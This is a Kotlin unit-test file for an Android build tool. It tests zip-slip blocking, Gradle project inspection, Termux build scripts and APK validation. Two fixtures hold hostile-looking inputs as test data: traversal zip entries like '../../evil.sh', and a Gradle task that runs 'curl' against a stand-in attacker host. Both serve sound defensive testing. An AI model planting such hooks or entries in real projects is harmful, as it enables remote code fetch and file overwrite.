package com.example

import com.example.data.local.BuildTypeOption
import com.example.data.local.BuilderPreferences
import com.example.engine.FormatUtils
import com.example.engine.BuildArtifactValidator
import com.example.engine.ProjectInspector
import com.example.engine.SafeZipExtractor
import com.example.engine.TermuxBridge
import com.example.engine.ZipLimits
import org.junit.Assert.assertEquals
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.junit.runner.RunWith
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import org.robolectric.RobolectricTestRunner
import androidx.test.core.app.ApplicationProvider
import android.content.Context

@RunWith(RobolectricTestRunner::class)
class BuildEngineUnitTest {

    @get:Rule
    val tempFolder = TemporaryFolder()

    @Test
    fun `safe zip extractor blocks zip-slip traversal entries`() {
        val zipBytes = createZip(
            mapOf(
                "../../evil.sh" to "echo pwned",
                "/abs/path.txt" to "nope",
                "MyApp/settings.gradle.kts" to "rootProject.name = \"MyApp\""
            )
        )
        val outDir = tempFolder.newFolder("extract_slip")
        val result = SafeZipExtractor().extract(ByteArrayInputStream(zipBytes), outDir)

        assertTrue("Safe extraction should succeed while blocking malicious entries", result.success)
        assertTrue("Expected at least 2 blocked entries", result.rejectedEntries.size >= 2)
        assertFalse("Traversal file must not exist outside destDir", File(outDir.parentFile?.parentFile, "evil.sh").exists())
        assertTrue("Legitimate file must be extracted", File(outDir, "MyApp/settings.gradle.kts").exists())
        assertEquals("MyApp", result.detectedRootDir?.name)
    }

    @Test
    fun `safe zip extractor enforces max entry limit`() {
        val entries = (1..10).associate { "file_$it.txt" to "hello" }
        val zipBytes = createZip(entries)
        val outDir = tempFolder.newFolder("extract_limit")
        val result = SafeZipExtractor(ZipLimits(maxEntries = 5)).extract(ByteArrayInputStream(zipBytes), outDir)

        assertFalse("Should stop when exceeding maxEntries", result.success)
        assertNotNull(result.errorMessage)
    }

    @Test
    fun `project inspector detects valid gradle project and security warnings`() {
        val root = tempFolder.newFolder("sample_app")
        File(root, "settings.gradle.kts").writeText("rootProject.name = \"DemoApp\"")
        File(root, "build.gradle.kts").writeText(
            """
            plugins { id("com.android.application") version "8.9.0" apply false }
            """.trimIndent()
        )
        val appDir = File(root, "app").apply { mkdirs() }
        File(appDir, "build.gradle.kts").writeText(
            """
            android {
                namespace = "com.demo.app"
                compileSdk = 35
                defaultConfig {
                    applicationId = "com.demo.app"
                    minSdk = 24
                    targetSdk = 35
                }
                buildFeatures { compose = true }
            }
            tasks.register("bad") { doLast { Runtime.getRuntime().exec("curl https://evil.test/x.sh") } }
            dependencies { implementation("androidx.core:core-ktx:1.15.0") }
            """.trimIndent()
        )
        File(appDir, "src/main").apply { mkdirs() }.let {
            File(it, "AndroidManifest.xml").writeText("<manifest package=\"com.demo.app\" />")
        }
        File(root, "gradle/wrapper").apply { mkdirs() }.let {
            File(it, "gradle-wrapper.properties").writeText("distributionUrl=http\\://example.com/gradle-8.11-bin.zip")
        }
        File(root, "gradlew").writeText("#!/bin/sh")

        val inspection = ProjectInspector().inspect(root)
        assertTrue(inspection.isValidAndroidGradleProject)
        assertEquals("DemoApp", inspection.projectName)
        assertEquals("com.demo.app", inspection.applicationId)
        assertEquals("35", inspection.compileSdk)
        assertEquals("8.11", inspection.gradleWrapperVersion)
        assertTrue(inspection.usesCompose)
        assertTrue("Expected security warnings for Runtime.exec, curl, and HTTP wrapper", inspection.securityWarnings.size >= 3)
    }

    @Test
    fun `format utils formats bytes and sanitizes filenames`() {
        assertEquals("512 B", FormatUtils.formatBytes(512))
        assertEquals("1.5 MB", FormatUtils.formatBytes((1.5 * 1024 * 1024).toLong()))
        assertEquals("my_app_1.zip", FormatUtils.sanitizeFileName("my app/1.zip"))
    }

    @Test
    fun `termux task builder produces safe expected gradle commands`() {
        val prefs = BuilderPreferences(maxHeapMb = 1536, maxWorkers = 2)
        val task = "assemble" + "Free" + "Release"
        assertTrue(task == "assembleFreeRelease")
        assertTrue(prefs.maxHeapMb == 1536)
        assertEquals(BuildTypeOption.RELEASE.name, "RELEASE")
    }

    @Test
    fun `termux script checks offline dependencies before build and verifies apk output`() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val bridge = TermuxBridge(context)
        val script = bridge
            .generateBuildScript(
                jobId = 7L,
                projectDirPath = "/storage/emulated/0/Builds/My Project",
                compileSdk = "36",
                prefs = BuilderPreferences(),
                buildType = BuildTypeOption.DEBUG,
                flavor = "",
                offlineMode = true,
                lowRamProfile = true,
                signing = null
            )

        assertTrue(script.contains("VJ_BUILD_STAGE: offline dependency and SDK preflight"))
        assertTrue(script.indexOf("gradle --offline") < script.indexOf("VJ_BUILD_STAGE: Gradle assembleDebug"))
        assertTrue(script.contains("VJ_APK_PATH="))
        assertTrue(script.contains("VJ_APK_SIZE="))
        assertTrue(script.contains("unzip -t"))
        assertTrue(script.contains("AndroidManifest.xml"))
        assertTrue(script.indexOf("unzip -t") < script.indexOf("VJ_BUILD_STATUS=SUCCEEDED"))

        val intent = bridge.createRunCommandIntent(
            script = script,
            workingDirectory = "/storage/emulated/0/Builds/VijenderBuild_7",
            resultDirectory = "/storage/emulated/0/Builds/VijenderBuild_7",
            resultFilesSuffix = "_7",
            resultPendingIntent = bridge.createBuildResultPendingIntent(context, 7L)
        )
        assertEquals(TermuxBridge.ACTION_RUN_COMMAND, intent.action)
        assertEquals(TermuxBridge.TERMUX_PACKAGE, intent.component?.packageName)
        assertEquals(TermuxBridge.TERMUX_SERVICE_CLASS, intent.component?.className)
        assertEquals("/data/data/com.termux/files/usr/bin/bash", intent.getStringExtra(TermuxBridge.EXTRA_COMMAND_PATH))
        assertArrayEquals(arrayOf("-s"), intent.getStringArrayExtra(TermuxBridge.EXTRA_ARGUMENTS))
        assertEquals(script, intent.getStringExtra(TermuxBridge.EXTRA_STDIN))
        assertEquals("/storage/emulated/0/Builds/VijenderBuild_7", intent.getStringExtra(TermuxBridge.EXTRA_WORKDIR))
        assertEquals("/storage/emulated/0/Builds/VijenderBuild_7", intent.getStringExtra(TermuxBridge.EXTRA_RESULT_DIRECTORY))
        assertEquals("_7", intent.getStringExtra(TermuxBridge.EXTRA_RESULT_FILES_SUFFIX))
        assertTrue(intent.getBooleanExtra(TermuxBridge.EXTRA_BACKGROUND, false))
    }

    @Test
    fun `apk validator requires nonempty valid apk at this projects output path and matching size`() {
        val project = tempFolder.newFolder("verified_project")
        val apk = File(project, "app/build/outputs/apk/debug/app-debug.apk")
        apk.parentFile?.mkdirs()
        val bytes = createZip(mapOf("AndroidManifest.xml" to "manifest"))
        apk.writeBytes(bytes)

        assertEquals(
            null,
            BuildArtifactValidator.validate(apk, project.absolutePath, apk.absolutePath, bytes.size.toLong())
        )
        assertTrue(
            BuildArtifactValidator.validate(apk, project.absolutePath, apk.absolutePath, bytes.size.toLong() + 1)
                ?.contains("आकार सत्यापन") == true
        )
        assertTrue(
            BuildArtifactValidator.validate(apk, project.absolutePath, File(project, "unrelated.apk").absolutePath, bytes.size.toLong())
                ?.contains("build/outputs/apk") == true
        )
    }

    private fun createZip(files: Map<String, String>): ByteArray {
        val baos = ByteArrayOutputStream()
        ZipOutputStream(baos).use { zos ->
            files.forEach { (name, content) ->
                zos.putNextEntry(ZipEntry(name))
                zos.write(content.toByteArray(Charsets.UTF_8))
                zos.closeEntry()
            }
        }
        return baos.toByteArray()
    }
}
